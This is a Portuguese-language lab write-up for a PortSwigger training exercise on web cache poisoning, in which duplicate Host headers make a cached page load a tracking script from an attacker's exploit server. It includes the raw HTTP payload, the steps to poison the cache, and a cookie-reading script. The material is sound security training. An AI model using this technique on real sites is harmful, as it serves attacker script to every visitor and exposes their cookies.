# Lab 03 — Web Cache Poisoning via Ambiguous Requests

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests  
**Categoria:** Host Header

## Objetivo
Envenenas o cache adicionando um segundo header Host cujo valor é refletido na URL de importação de script, enquanto o primeiro Host é usado para validação.

## Vulnerabilidade
O servidor valida o primeiro header `Host` mas reflete o segundo na URL do script JavaScript de rastreamento. O cache ignora o segundo header na construção da cache key, armazenando a resposta como se fosse genérica. Isso permite envenenas o cache com uma URL de script apontando para o exploit server.

## Passos para resolver
1. Envie `GET /` para o Repeater
2. Confirme que modificar o Host único bloqueia o acesso
3. Adicione um segundo header Host com valor diferente
4. Observe que o segundo Host é refletido na URL de `/resources/js/tracking.js`
5. Configure o exploit server com `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. Adicione cache-buster inicialmente para confirmar o comportamento
7. Reenvie sem cache-buster até `X-Cache: hit`
8. Vítima acessa a página e o script malicioso é carregado do exploit server

## Payload
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Host: EXPLOIT-SERVER-ID.exploit-server.net

```

## Por que funciona
Quando duas instâncias do mesmo header são enviadas, diferentes componentes da infraestrutura os processam de formas distintas. O mecanismo de validação usa o primeiro `Host` (legítimo) para verificar se a requisição é válida, enquanto o código de geração de URLs usa o segundo `Host` (malicioso) ao construir a URL do script de rastreamento. O cache, por sua vez, constrói a cache key usando apenas o primeiro `Host` e ignora o segundo, armazenando a resposta envenenada como se fosse a resposta legítima para todos os usuários.
